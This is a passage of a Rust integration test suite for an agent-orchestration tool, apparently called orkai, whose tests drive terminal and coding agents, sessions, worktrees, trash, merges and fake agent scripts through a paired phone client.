    let kept = |repo: &Path| !git_output(repo, &["branch", "--list", &tree.branch]).is_empty();
    wait_until("the last user of the worktree deletes it", || !tree.path.exists() && !kept(&pair.repo));
}

#[test]
fn removing_the_continuation_first_keeps_the_worktree_of_the_old_agent() {
    let mut pair = a_terminal_continued_in_the_same_worktree();
    let tree = pair.fx.store.load_agent(pair.old).unwrap().worktree.unwrap();
    let new = pair.new;
    let item = stop_and_remove(&mut pair, new);
    purge(&mut pair, item);
    assert!(tree.path.join("work.txt").exists(), "the old agent still works in it");
    assert!(pair.fx.store.load_agent(pair.old).is_ok());
}

#[test]
fn the_old_agent_cannot_merge_commit_or_open_a_pull_request_while_its_continuation_lives() {
    let mut pair = a_terminal_continued_in_the_same_worktree();
    let tree = pair.fx.store.load_agent(pair.old).unwrap().worktree.unwrap();
    let main_before = git_output(&pair.repo, &["rev-parse", "main"]);
    let branch_before = git_output(&tree.path, &["rev-parse", "HEAD"]);
    let pointing_at_new = format!("continues in #{}", pair.new);
    for message in [
        PhoneMsg::Merge { agent: pair.old },
        PhoneMsg::OpenPr { agent: pair.old, commit: None, title: None, body: None, files: None },
        PhoneMsg::OpenPr { agent: pair.old, commit: Some("commit it".into()), title: None, body: None, files: None },
    ] {
        pair.phone.send(&message);
        let said = notice_with(&mut pair.phone, &["continues in"]);
        assert!(said.contains(&pointing_at_new), "{said}");
    }
    assert_eq!(git_output(&pair.repo, &["rev-parse", "main"]), main_before, "nothing was merged");
    assert_eq!(git_output(&tree.path, &["rev-parse", "HEAD"]), branch_before, "nothing was committed");

    pair.phone.send(&PhoneMsg::Stop { agent: pair.new });
    pair.phone.overview_where(|o| agent(o, pair.new).is_some_and(|a| a.state == AgentState::Exited));
    pair.phone.send(&PhoneMsg::Stop { agent: pair.old });
    pair.phone.overview_where(|o| agent(o, pair.old).is_some_and(|a| a.state == AgentState::Exited));
    pair.phone.send(&PhoneMsg::Merge { agent: pair.old });
    let said = notice_with(&mut pair.phone, &["merged into", "nothing new", "failed", "continues in"]);
    assert!(!said.contains("continues in"), "a continuation that stopped no longer blocks the merge: {said}");
}

#[test]
fn a_bad_request_from_the_phone_gets_a_notice_and_changes_nothing() {
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.overview_where(|_| true);
    phone.send(&PhoneMsg::Start(StartRequest {
        kind: AgentKind::Terminal,
        session: "default".into(),
        cwd: fx.dir.join("missing").to_string_lossy().into_owned(),
        task: String::new(),
        worktree: false,
        bypass: false,
        remote_control: false,
        model: None,
        effort: None,
        attachments: Vec::new(),
        profile: None,
    }));
    let text = phone.until(|message| match message {
        BridgeMsg::Notice { text, .. } => Some(text),
        _ => None,
    });
    assert!(text.contains("is not a folder"), "{text}");
    assert!(fx.store.list_agents().unwrap().is_empty());
}

#[test]
fn a_running_agent_moves_to_another_session_without_noticing() {
    let fx = fixture();
    fx.store.create_session("work").unwrap();
    let id = start_terminal(&fx, "shell");
    let holder = fx.store.read_runtime(id).unwrap().unwrap();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.overview_where(|overview| agent(overview, id).is_some_and(running));
    phone.send(&PhoneMsg::Open { agent: id, rows: 30, cols: 60 });
    phone.screen_where(|screen, _| screen.full && screen.agent == id);

    phone.send(&PhoneMsg::MoveAgent { agent: id, session: "work".into() });
    let overview = phone.overview_where(|overview| agent(overview, id).is_some_and(|agent| agent.session == "work"));
    assert!(running(agent(&overview, id).unwrap()));
    assert_eq!(overview.sessions.iter().find(|s| s.name == "work").map(|s| s.agents), Some(1));
    assert_eq!(overview.sessions.iter().find(|s| s.name == "default").map(|s| s.agents), Some(0));
    assert_eq!(fx.store.load_agent(id).unwrap().session, "work");
    assert_eq!(fx.store.read_runtime(id).unwrap().unwrap(), holder, "the same holder keeps running");
    assert_eq!(fx.store.read_exit(id).unwrap(), None);

    phone.send(&PhoneMsg::Send { text: "echo moved-$((40+2))".into() });
    let marker = if cfg!(windows) { "moved-$((40+2))" } else { "moved-42" };
    phone.screen_where(|_, text| text.lines().any(|line| line.trim() == marker));

    phone.send(&PhoneMsg::MoveAgent { agent: id, session: "nowhere".into() });
    let text = phone.until(|message| match message {
        BridgeMsg::Notice { text, tone: Tone::Error } => Some(text),
        _ => None,
    });
    assert!(text.contains("could not move the agent") && text.contains("nowhere"), "{text}");
    assert_eq!(fx.store.load_agent(id).unwrap().session, "work");
}

#[test]
fn the_phone_creates_sessions_and_browses_folders() {
    let fx = fixture();
    std::fs::create_dir_all(fx.dir.join("alpha")).unwrap();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.send(&PhoneMsg::Session { name: "mobile".into() });
    phone.overview_where(|overview| overview.sessions.iter().any(|s| s.name == "mobile"));
    phone.send(&PhoneMsg::Folders {
        path: fx.dir.to_string_lossy().into_owned(),
        hidden: false,
        places: false,
        seq: 0,
    });
    let names = phone.until(|message| match message {
        BridgeMsg::Folders { dirs, .. } => Some(dirs.into_iter().map(|dir| dir.name).collect::<Vec<_>>()),
        _ => None,
    });
    assert!(names.contains(&"alpha".to_string()), "{names:?}");
}

#[test]
fn every_paired_phone_sees_the_same_workspace_live() {
    let fx = fixture();
    let mut first = Phone::pair(fx.port, &fx.secret);
    let mut second = Phone::pair(fx.port, &fx.secret);
    first.overview_where(|_| true);
    second.overview_where(|_| true);
    let id = add_agent(&fx.store, "shared-view", fx.dir.clone());
    first.overview_where(|overview| agent(overview, id).is_some());
    second.overview_where(|overview| agent(overview, id).is_some());
}

struct Window(Vec<BridgeMsg>);

impl Outbox for Window {
    fn deliver(&mut self, plain: &[u8]) -> std::io::Result<()> {
        self.0.push(serde_json::from_slice(plain).map_err(std::io::Error::other)?);
        Ok(())
    }
}

fn pump_until<T>(peer: &mut Peer, window: &mut Window, mut wanted: impl FnMut(&BridgeMsg) -> Option<T>) -> T {
    let deadline = Instant::now() + TIMEOUT;
    while Instant::now() < deadline {
        peer.wait(window).unwrap();
        if let Some(found) = window.0.drain(..).find_map(|message| wanted(&message)) {
            return found;
        }
    }
    panic!("the message did not arrive in time");
}

#[test]
fn a_window_without_a_socket_drives_the_hub_through_its_inbox() {
    let fx = fixture();
    let launcher = Launcher::new(fx.store.clone(), Config::default(), Path::new(env!("CARGO_BIN_EXE_orkai"))).unwrap();
    let hub = Hub::new(launcher, HOST.to_string());
    let mut peer = Peer::join(&hub);
    let mut window = Window(Vec::new());
    let host = pump_until(&mut peer, &mut window, |message| match message {
        BridgeMsg::State(overview) => Some(overview.host.clone()),
        _ => None,
    });
    assert_eq!(host, HOST);
    assert_eq!(hub.phones(), 1);
    let cwd = fx.dir.join("window");
    std::fs::create_dir_all(&cwd).unwrap();
    let start = PhoneMsg::Start(StartRequest {
        kind: AgentKind::Terminal,
        session: "default".into(),
        cwd: cwd.to_string_lossy().into_owned(),
        task: String::new(),
        worktree: false,
        bypass: false,
        remote_control: false,
        model: None,
        effort: None,
        attachments: Vec::new(),
        profile: None,
    });
    peer.inbox().send(Event::Inbound(start)).unwrap();
    let started = pump_until(&mut peer, &mut window, |message| match message {
        BridgeMsg::State(overview) => {
            overview.agents.iter().find(|agent| running(agent)).map(|agent| agent.name.clone())
        }
        _ => None,
    });
    assert_eq!(started, "term-1");
    peer.handle(
        PhoneMsg::Folders { path: fx.dir.to_string_lossy().into_owned(), hidden: false, places: false, seq: 0 },
        &mut window,
    )
    .unwrap();
    let names = pump_until(&mut peer, &mut window, |message| match message {
        BridgeMsg::Folders { dirs, .. } => Some(dirs.iter().map(|dir| dir.name.clone()).collect::<Vec<_>>()),
        _ => None,
    });
    assert!(names.contains(&"window".to_string()), "{names:?}");
    drop(peer);
    assert_eq!(hub.phones(), 0, "a closed window leaves the hub");
}

#[test]
fn a_paste_types_the_text_and_leaves_the_enter_to_the_user() {
    let fx = fixture();
    let id = start_terminal(&fx, "paste");
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.overview_where(|overview| agent(overview, id).is_some_and(running));
    phone.send(&PhoneMsg::Open { agent: id, rows: 30, cols: 70 });
    phone.screen_where(|screen, _| screen.full && screen.agent == id);
    phone.send(&PhoneMsg::Paste { text: "echo orkai-paste-$((40+2))".into() });
    phone.screen_where(|_, text| text.contains("echo orkai-paste-$((40+2))"));
    std::thread::sleep(Duration::from_millis(1500));
    phone.send(&PhoneMsg::Keys { data: "x".into() });
    phone.screen_where(|_, text| text.contains("echo orkai-paste-$((40+2))x"));
    phone.send(&PhoneMsg::Keys { data: "\r".into() });
    let marker = if cfg!(windows) { "orkai-paste-$((40+2))x" } else { "orkai-paste-42x" };
    phone.screen_where(|_, text| text.lines().any(|line| line.trim() == marker));
}

#[test]
fn keys_named_by_the_browser_are_typed_into_the_agent() {
    let fx = fixture();
    let id = start_terminal(&fx, "keys");
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.overview_where(|overview| agent(overview, id).is_some_and(running));
    phone.send(&PhoneMsg::Open { agent: id, rows: 30, cols: 70 });
    phone.screen_where(|screen, _| screen.full && screen.agent == id);
    let press = |key: &str| PhoneMsg::Key { key: key.into(), ctrl: false, alt: false, shift: false };
    for key in ["e", "c", "h", "o", " ", "o", "r", "k", "a", "i", "-", "k", "e", "y", "s", "Enter"] {
        phone.send(&press(key));
    }
    phone.screen_where(|_, text| text.lines().any(|line| line.trim() == "orkai-keys"));
}

#[test]
fn a_peek_shows_the_last_lines_of_each_running_agent() {
    let fx = fixture();
    let id = start_terminal(&fx, "peek");
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.overview_where(|overview| agent(overview, id).is_some_and(running));
    phone.send(&PhoneMsg::Open { agent: id, rows: 30, cols: 70 });
    phone.screen_where(|screen, _| screen.full && screen.agent == id);
    phone.send(&PhoneMsg::Keys { data: "echo orkai-peek\r".into() });
    phone.screen_where(|_, text| text.lines().filter(|line| line.contains("orkai-peek")).count() >= 2);
    phone.send(&PhoneMsg::Close);
    phone.send(&PhoneMsg::Peek { agents: vec![id, id + 100], rows: 4 });
    let previews = phone.until(|message| match message {
        BridgeMsg::Peek { previews } => Some(previews),
        _ => None,
    });
    assert_eq!(previews.len(), 1, "an agent that is not running has no preview");
    assert_eq!(previews[0].agent, id);
    assert!(previews[0].lines.len() <= 4);
    let text: String = previews[0].lines.iter().flatten().map(|run| run.0.as_str()).collect();
    assert!(text.contains("orkai-peek"), "{text}");
}

#[test]
fn new_settings_reach_the_window_without_restarting_the_hub() {
    let fx = fixture();
    let launcher = Launcher::new(fx.store.clone(), Config::default(), Path::new(env!("CARGO_BIN_EXE_orkai"))).unwrap();
    let hub = Hub::new(launcher, HOST.to_string());
    let mut peer = Peer::join(&hub);
    let mut window = Window(Vec::new());
    let installed = |claude: &str| Config { claude_command: claude.to_string(), ..Config::default() };
    hub.reconfigure(installed(env!("CARGO_BIN_EXE_orkai"))).unwrap();
    assert_eq!(hub.launcher().config().claude_command, env!("CARGO_BIN_EXE_orkai"));
    pump_until(&mut peer, &mut window, |message| match message {
        BridgeMsg::State(overview) if overview.kinds.contains(&AgentKind::Claude) => Some(()),
        _ => None,
    });
    hub.reconfigure(installed("orkai-no-such-program")).unwrap();
    assert!(!hub.kinds().contains(&AgentKind::Claude));
    let kinds = pump_until(&mut peer, &mut window, |message| match message {
        BridgeMsg::State(overview) if !overview.kinds.contains(&AgentKind::Claude) => Some(overview.kinds.clone()),
        _ => None,
    });
    assert!(kinds.contains(&AgentKind::Terminal));
}

#[test]
fn the_details_of_an_agent_and_its_restart_come_from_the_core() {
    let fx = fixture();
    let id = start_terminal(&fx, "details");
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.overview_where(|overview| agent(overview, id).is_some_and(running));
    phone.send(&PhoneMsg::Details { agent: id });
    let details = phone.until(|message| match message {
        BridgeMsg::Details(details) => Some(details),
        _ => None,
    });
    assert_eq!(details.agent, id);
    assert!(details.subagents.is_empty() && details.overlaps.is_empty());
    assert_eq!(details.changes, None, "a terminal outside a git repository has no changes to show");
    assert_eq!(details.commits, None, "nor commits");
    phone.send(&PhoneMsg::CrossReview { agent: id, reviewer: String::new() });
    let refused = phone.until(|message| match message {
        BridgeMsg::Notice { text, tone: Tone::Error } => Some(text),
        _ => None,
    });
    assert!(refused.contains("no worktree"), "{refused}");
    phone.send(&PhoneMsg::Restart { agent: id });
    let busy = phone.until(|message| match message {
        BridgeMsg::Notice { text, tone: Tone::Error } => Some(text),
        _ => None,
    });
    assert!(busy.contains("still running"), "{busy}");
    phone.send(&PhoneMsg::Stop { agent: id });
    phone.overview_where(|overview| agent(overview, id).is_some_and(|a| a.state == AgentState::Exited));
    phone.send(&PhoneMsg::Restart { agent: id });
    phone.overview_where(|overview| agent(overview, id).is_some_and(running));
}

#[test]
fn sessions_are_renamed_and_deleted_and_trust_needs_a_repository() {
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.send(&PhoneMsg::Session { name: "nightly".into() });
    phone.overview_where(|overview| overview.sessions.iter().any(|session| session.name == "nightly"));
    phone.send(&PhoneMsg::RenameSession { name: "nightly".into(), to: "weekly".into() });
    phone.overview_where(|overview| {
        overview.sessions.iter().any(|session| session.name == "weekly")
            && !overview.sessions.iter().any(|session| session.name == "nightly")
    });
    phone.send(&PhoneMsg::RenameSession { name: "default".into(), to: "home".into() });
    phone.overview_where(|overview| {
        overview.sessions.iter().any(|session| session.name == "home")
            && !overview.sessions.iter().any(|session| session.name == "default")
            && overview.session == "home"
    });
    phone.send(&PhoneMsg::DeleteSession { name: "home".into() });
    phone.overview_where(|overview| {
        overview.sessions.iter().map(|session| session.name.as_str()).collect::<Vec<_>>() == ["weekly"]
            && overview.session == "weekly"
    });
    phone.send(&PhoneMsg::DeleteSession { name: "weekly".into() });
    phone.overview_where(|overview| {
        overview.sessions.iter().map(|session| session.name.as_str()).collect::<Vec<_>>() == ["default"]
            && overview.session == "default"
    });
    let plain = fx.dir.join("plain");
    std::fs::create_dir_all(&plain).unwrap();
    phone.send(&PhoneMsg::Trust { cwd: plain.to_string_lossy().into_owned(), command: None });
    phone.until(|message| match message {
        BridgeMsg::Notice { tone: Tone::Error, .. } => Some(()),
        _ => None,
    });
}

fn start_in_session(phone: &mut Phone, session: &str, cwd: &Path) {
    phone.send(&PhoneMsg::Start(StartRequest {
        kind: AgentKind::Terminal,
        session: session.into(),
        cwd: cwd.to_string_lossy().into_owned(),
        task: String::new(),
        worktree: false,
        bypass: false,
        remote_control: false,
        model: None,
        effort: None,
        attachments: Vec::new(),
        profile: None,
    }));
}

#[test]
fn deleting_a_session_with_agents_sends_them_to_the_trash_together_and_restoring_brings_them_back() {
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.overview_where(|_| true);
    let cwd = fx.dir.join("project");
    std::fs::create_dir_all(&cwd).unwrap();
    phone.send(&PhoneMsg::Session { name: "nightly".into() });
    phone.overview_where(|overview| overview.sessions.iter().any(|session| session.name == "nightly"));
    start_in_session(&mut phone, "nightly", &cwd);
    start_in_session(&mut phone, "nightly", &cwd);
    let both = phone.overview_where(|overview| {
        overview.agents.iter().filter(|a| a.session == "nightly" && running(a)).count() == 2
    });
    let ids: Vec<AgentId> = both.agents.iter().map(|a| a.id).collect();

    phone.send(&PhoneMsg::DeleteSession { name: "nightly".into() });
    let (item, agents) = phone.until(|message| match message {
        BridgeMsg::Trashed { item, name, agents } if name == "nightly" => Some((item, agents)),
        _ => None,
    });
    assert_eq!(agents, 2, "the running agents were stopped and trashed with the session");
    let gone = phone.overview_where(|overview| {
        overview.agents.is_empty() && !overview.sessions.iter().any(|session| session.name == "nightly")
    });
    assert_eq!(gone.trash, 1, "a session is one item in the trash");
    let items = trash_list(&mut phone);
    assert_eq!((items[0].kind, items[0].name.as_str(), items[0].agents), (ItemKind::Session, "nightly", 2));

    phone.send(&PhoneMsg::RestoreTrash { id: item });
    let back = phone.overview_where(|overview| {
        overview.sessions.iter().any(|session| session.name == "nightly")
            && overview.agents.iter().filter(|a| a.session == "nightly").count() == 2
            && overview.trash == 0
    });
    let mut restored: Vec<AgentId> = back.agents.iter().map(|a| a.id).collect();
    restored.sort_unstable();
    let mut original = ids;
    original.sort_unstable();
    assert_eq!(restored, original, "the same agents are back");
}

#[test]
fn emptying_the_trash_deletes_everything_that_is_listed_and_a_deleted_item_cannot_come_back() {
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.overview_where(|_| true);
    let cwd = fx.dir.join("project");
    std::fs::create_dir_all(&cwd).unwrap();
    let first = add_agent(&fx.store, "first", cwd.clone());
    let second = add_agent(&fx.store, "second", cwd);
    phone.overview_where(|o| agent(o, first).is_some() && agent(o, second).is_some());
    for id in [first, second] {
        std::fs::write(fx.store.home().exit_file(id), r#"{"code":0,"at_ms":1}"#).unwrap();
    }
    phone.overview_where(|o| {
        [first, second].iter().all(|id| agent(o, *id).is_some_and(|a| a.state == AgentState::Exited))
    });
    phone.send(&PhoneMsg::Remove { agent: first });
    let item = trashed_item(&mut phone, "first");
    phone.send(&PhoneMsg::Remove { agent: second });
    trashed_item(&mut phone, "second");
    assert_eq!(trash_list(&mut phone).len(), 2);

    phone.send(&PhoneMsg::EmptyTrash);
    assert!(trash_list(&mut phone).is_empty());
    wait_until("both folders are deleted", || {
        std::fs::read_dir(fx.store.home().trash_dir()).map_or(true, |dir| dir.count() == 0)
    });
    phone.send(&PhoneMsg::RestoreTrash { id: item });
    phone.until(|message| match message {
        BridgeMsg::Notice { tone: Tone::Error, .. } => Some(()),
        _ => None,
    });
    assert!(fx.store.list_agents().unwrap().is_empty());
}

#[test]
fn picking_a_racer_sends_the_others_to_the_trash_and_keeps_their_worktrees_until_the_deadline() {
    let fx = fixture();
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.overview_where(|_| true);
    let repo = fx.dir.join("repo");
    std::fs::create_dir_all(&repo).unwrap();
    git(&repo, &["init", "-q", "-b", "main"]);
    git(&repo, &["config", "user.email", "test@orkai.dev"]);
    git(&repo, &["config", "user.name", "orkai test"]);
    git(&repo, &["config", "commit.gpgsign", "false"]);
    std::fs::write(
        repo.join("readme.txt"),
        "hello
",
    )
    .unwrap();
    git(&repo, &["add", "."]);
    git(&repo, &["commit", "-q", "-m", "start"]);
    let size = TermSize { rows: 24, cols: 80 };
    let draft = |name: &str| NewAgent {
        session: "default".into(),
        name: name.into(),
        kind: AgentKind::Terminal,
        cwd: repo.clone(),
        task: String::new(),
    };
    let winner = fx.hub.launcher().create(draft("winner"), size, true, false, false, Default::default()).unwrap();
    let loser = fx.hub.launcher().create(draft("loser"), size, true, false, false, Default::default()).unwrap();
    for id in [winner.id, loser.id] {
        let mut record = fx.store.load_agent(id).unwrap();
        record.race = Some(7);
        fx.store.save_agent(&record).unwrap();
    }
    let (win_tree, lose_tree) = (winner.worktree.clone().unwrap(), loser.worktree.clone().unwrap());
    std::fs::write(
        win_tree.path.join("won.txt"),
        "the answer
",
    )
    .unwrap();
    std::fs::write(
        lose_tree.path.join("lost.txt"),
        "the discarded try
",
    )
    .unwrap();
    phone.overview_where(|o| {
        [winner.id, loser.id]
            .iter()
            .all(|id| agent(o, *id).is_some_and(|a| a.state == AgentState::Idle && a.race == Some(7)))
    });

    let item = pick_when_settled(&mut phone, winner.id, "loser");
    let after = phone.overview_where(|o| agent(o, loser.id).is_none() && o.trash == 1);
    assert!(agent(&after, winner.id).is_some(), "the winner stays");
    assert!(lose_tree.path.join("lost.txt").exists(), "the discarded work waits in its worktree");
    assert!(!git_output(&repo, &["branch", "--list", &lose_tree.branch]).is_empty(), "and its branch");
    assert_eq!(trash_list(&mut phone)[0].name, "loser");

    phone.send(&PhoneMsg::PurgeTrash { id: item });
    wait_until("the loser worktree is deleted at the end", || {
        !lose_tree.path.exists() && git_output(&repo, &["branch", "--list", &lose_tree.branch]).is_empty()
    });
    assert!(win_tree.path.exists(), "the winner worktree is not touched");
}

fn pick_when_settled(phone: &mut Phone, winner: AgentId, loser: &str) -> u64 {
    let deadline = Instant::now() + TIMEOUT;
    loop {
        phone.send(&PhoneMsg::Pick { agent: winner });
        let picked = phone.until(|message| match message {
            BridgeMsg::Trashed { item, name, .. } if name == loser => Some(Some(item)),
            BridgeMsg::Notice { tone: Tone::Warn, text } if text.starts_with("wait for") => Some(None),
            _ => None,
        });
        if let Some(item) = picked {
            return item;
        }
        assert!(Instant::now() < deadline, "the winner never settled after its first prompt");
        std::thread::sleep(Duration::from_millis(200));
    }
}

fn git(dir: &Path, args: &[&str]) {
    let status = std::process::Command::new("git").args(args).current_dir(dir).status().unwrap();
    assert!(status.success(), "git {args:?}");
}

fn git_output(dir: &Path, args: &[&str]) -> String {
    let output = std::process::Command::new("git").args(args).current_dir(dir).output().unwrap();
    assert!(output.status.success(), "git {args:?}");
    String::from_utf8_lossy(&output.stdout).trim().to_string()
}

fn details_of(phone: &mut Phone, id: AgentId) -> Details {
    phone.send(&PhoneMsg::Details { agent: id });
    phone.until(|message| match message {
        BridgeMsg::Details(details) if details.agent == id => Some(details),
        _ => None,
    })
}

#[test]
fn an_agent_outside_a_worktree_shows_diffs_and_commits_what_is_pending_in_its_folder() {
    let fx = fixture();
    let repo = fx.dir.join("folder");
    std::fs::create_dir_all(&repo).unwrap();
    git(&repo, &["init", "-q"]);
    git(&repo, &["config", "user.email", "test@orkai.dev"]);
    git(&repo, &["config", "user.name", "orkai test"]);
    git(&repo, &["config", "core.autocrlf", "false"]);
    std::fs::write(repo.join("cart.js"), "one\n").unwrap();
    git(&repo, &["add", "."]);
    git(&repo, &["commit", "-q", "-m", "start"]);
    let id = add_agent(&fx.store, "folder", repo.clone());
    let mut phone = Phone::pair(fx.port, &fx.secret);
    phone.overview_where(|overview| agent(overview, id).is_some());
    let clean = details_of(&mut phone, id);
    assert_eq!(clean.changes, Some(Vec::new()), "a clean folder has nothing pending");
    let commits = clean.commits.expect("a folder inside git shows its commits");
    assert_eq!(commits.iter().map(|commit| commit.subject.as_str()).collect::<Vec<_>>(), ["start"]);
    assert_eq!(commits[0].hash, git_output(&repo, &["rev-parse", "--short", "HEAD"]));
    assert_eq!(commits[0].author, "orkai test");
    assert!(!commits[0].on_branch);

    std::fs::write(repo.join("cart.js"), "one\ntwo\n").unwrap();
    std::fs::write(repo.join("tax.js"), "tax\n").unwrap();
    let details = details_of(&mut phone, id);
    let files: Vec<(String, usize, usize)> =
        details.changes.unwrap().into_iter().map(|file| (file.path, file.insertions, file.deletions)).collect();
    assert_eq!(files, [("cart.js".to_string(), 1, 0), ("tax.js".to_string(), 1, 0)]);
    assert!(details.overlaps.is_empty());

    phone.send(&PhoneMsg::Diff { agent: id });
    let (branch, text) = phone.until(|message| match message {
        BridgeMsg::Diff { agent, branch, text, .. } if agent == id => Some((branch, text)),
        _ => None,
    });
    assert_eq!(branch, git_output(&repo, &["branch", "--show-current"]));
    assert!(text.contains("cart.js") && text.contains("two") && text.contains("tax.js"), "{text}");

    phone.send(&PhoneMsg::Merge { agent: id });
    let done = phone.until(|message| match message {
        BridgeMsg::Notice { text, tone: Tone::Success } => Some(text),
        _ => None,
    });
    let tip = git_output(&repo, &["rev-parse", "--short", "HEAD"]);
    assert_eq!(done, format!("committed to {branch} as {tip}"));
    assert_eq!(git_output(&repo, &["log", "-1", "--format=%s"]), "folder");
    assert!(git_output(&repo, &["status", "--porcelain"]).is_empty());
    let committed = details_of(&mut phone, id);
    assert_eq!(committed.changes, Some(Vec::new()));
    let latest: Vec<String> = committed.commits.unwrap().into_iter().map(|commit| commit.subject).collect();
    assert_eq!(latest, ["folder", "start"], "the commit Octo made shows up first, like in git log");

    phone.send(&PhoneMsg::Merge { agent: id });
    let nothing = phone.until(|message| match message {
        BridgeMsg::Notice { text, tone: Tone::Info } if text.starts_with("nothing") => Some(text),
        _ => None,
    });
    assert_eq!(nothing, "nothing is pending to commit");
    assert_eq!(git_output(&repo, &["rev-parse", "--short", "HEAD"]), tip);
}

#[test]
fn the_overview_counts_the_changes_of_each_worktree() {
    let fx = fixture();
    let repo = fx.dir.join("repo");
    std::fs::create_dir_all(&repo).unwrap();
    git(&repo, &["init", "-q"]);
    git(&repo, &["config", "user.email", "test@orkai.dev"]);
    git(&repo, &["config", "user.name", "orkai test"]);
    std::fs::write(repo.join("cart.js"), "one\n").unwrap();
    git(&repo, &["add", "."]);
    git(&repo, &["commit", "-q", "-m", "start"]);
    let config = Config { claude_command: env!("CARGO_BIN_EXE_orkai").to_string(), ..Config::default() };
    let launcher = Launcher::new(fx.store.clone(), config, Path::new(env!("CARGO_BIN_EXE_orkai"))).unwrap();
    let hub = Hub::new(launcher, HOST.to_string());
    let mut peer = Peer::join(&hub);
    let mut window = Window(Vec::new());
    let start = PhoneMsg::Start(StartRequest {
        kind: AgentKind::Claude,
        session: "default".into(),
        cwd: repo.to_string_lossy().into_owned(),
        task: "count the changes".into(),
        worktree: true,
        bypass: false,
        remote_control: false,
        model: None,
        effort: None,
        attachments: Vec::new(),
        profile: None,
    });
    peer.inbox().send(Event::Inbound(start)).unwrap();
    let id = pump_until(&mut peer, &mut window, |message| match message {
        BridgeMsg::State(overview) => overview.agents.iter().find(|agent| agent.branch.is_some()).map(|agent| agent.id),
        _ => None,
    });
    let worktree = fx.store.load_agent(id).unwrap().worktree.unwrap();
    std::fs::write(worktree.path.join("cart.js"), "one\ntwo\nthree\n").unwrap();
    std::fs::write(worktree.path.join("tax.js"), "tax\n").unwrap();
    let changes = pump_until(&mut peer, &mut window, |message| match message {
        BridgeMsg::State(overview) => {
            agent(overview, id).and_then(|agent| agent.changes).filter(|changes| changes.files == 2)
        }
        _ => None,
    });
    assert_eq!((changes.insertions, changes.deletions), (3, 0));
}

#[test]
fn an_agent_is_never_started_twice_at_the_same_time() {
    let fx = fixture();
    let launcher = Launcher::new(fx.store.clone(), Config::default(), Path::new(env!("CARGO_BIN_EXE_orkai"))).unwrap();
    let hub = Hub::new(launcher, HOST.to_string());
    let first = hub.try_relaunch(7).expect("nothing is starting agent 7 yet");
    assert!(hub.try_relaunch(7).is_none(), "a second start waits for the first");
    assert!(hub.try_relaunch(8).is_some(), "other agents are not held back");
    drop(first);
    assert!(hub.try_relaunch(7).is_some(), "once the first start ends, the agent can start again");
}

const LAUNCH_TIMEOUT: Duration = Duration::from_secs(60);
const TURN_ENDED: &str = "turn-ended";
const TASK: &str = "fix the login";
const BUSY_SCREEN: &str = "Working (esc to interrupt)";
const OPENCODE_BUSY_SCREEN: &str = "esc interrupt";
const TRUST_QUESTION: &str = "Do you trust the files in this folder?";
static ONE_LAUNCH_AT_A_TIME: Mutex<()> = Mutex::new(());

const FAKE_PS1_HEAD: &str = r#"
Add-Type -Namespace Orkai -Name Console -MemberDefinition @'
[DllImport("kernel32.dll")] public static extern IntPtr GetStdHandle(int handle);
[DllImport("kernel32.dll")] public static extern bool SetConsoleMode(IntPtr handle, int mode);
'@
[void][Orkai.Console]::SetConsoleMode([Orkai.Console]::GetStdHandle(-10), 0x200)
[void][Orkai.Console]::SetConsoleMode([Orkai.Console]::GetStdHandle(-11), 0x7)
$e = [char]27
"#;

#[derive(Clone, Copy)]
enum Fake {
    Prompt,
    ReadLine,
    Say(&'static str),
    Hook(&'static str),
    Sleep(u32),
    EndTurn,
    Hang,
    Crash,
}

fn fake_ps1(fx: &Fixture, step: Fake) -> String {
    let home = fx.store.home().root().display();
    let exe = env!("CARGO_BIN_EXE_orkai");
    let command = orkai::hooks::HOOK_COMMAND;
    let id = orkai::launch::AGENT_ID_ENV;
    match step {
        Fake::Prompt => "[Console]::Write(\"$e[2J$e[H$e[?2004h> ready`r`n\")".to_string(),
        Fake::ReadLine => "while (($c = [char][Console]::In.Read()) -ne [char]13) { [Console]::Write($c) }".to_string(),
        Fake::Say(text) => format!("[Console]::Write(\"$e[2J$e[999;1H{text}\")"),
        Fake::Hook(event) => format!(
            "$env:{}='{home}'; [IO.File]::WriteAllText(\"$PWD\\{event}.json\", '{{\"hook_event_name\":\"{event}\"}}'); cmd /c \"{exe} {command} claude %{id}% < {event}.json\"",
            orkai::paths::HOME_ENV
        ),
        Fake::Sleep(ms) => format!("Start-Sleep -Milliseconds {ms}"),
        Fake::EndTurn => format!("[void](New-Item {TURN_ENDED} -Force)"),
        Fake::Hang => "Start-Sleep -Seconds 120".to_string(),
        Fake::Crash => "exit 3".to_string(),
    }
}

fn fake_sh(fx: &Fixture, step: Fake) -> String {
    let home = fx.store.home().root().display();
    let exe = env!("CARGO_BIN_EXE_orkai");
    let command = orkai::hooks::HOOK_COMMAND;
    let id = orkai::launch::AGENT_ID_ENV;
    match step {
        Fake::Prompt => r"printf '\033[2J\033[H\033[?2004h> ready\r\n'".to_string(),
        Fake::ReadLine => "read -r orkai_line\ncase \"$orkai_line\" in *'[200~'*) while :; do case \"$orkai_line\" in *'[201~'*) break;; esac; read -r orkai_line || break; done;; esac".to_string(),
        Fake::Say(text) => format!(r"printf '\033[2J\033[999;1H{text}'"),
        Fake::Hook(event) => format!(
            "printf '%s' '{{\"hook_event_name\":\"{event}\"}}' | {}='{home}' '{exe}' {command} claude \"${id}\"",
            orkai::paths::HOME_ENV
        ),
        Fake::Sleep(ms) => format!("sleep {}.{:03}", ms / 1_000, ms % 1_000),
        Fake::EndTurn => format!(": > {TURN_ENDED}"),
        Fake::Hang => "sleep 120".to_string(),
        Fake::Crash => "exit 3".to_string(),
    }
}

fn fake_agent(fx: &Fixture, name: &str, steps: &[Fake]) -> (String, Vec<String>) {
    if cfg!(windows) {
        let lines: Vec<String> = steps.iter().map(|step| fake_ps1(fx, *step)).collect();
        let script = fx.dir.join(format!("{name}.ps1"));
        std::fs::write(&script, format!("{FAKE_PS1_HEAD}{}\n", lines.join("\n"))).unwrap();
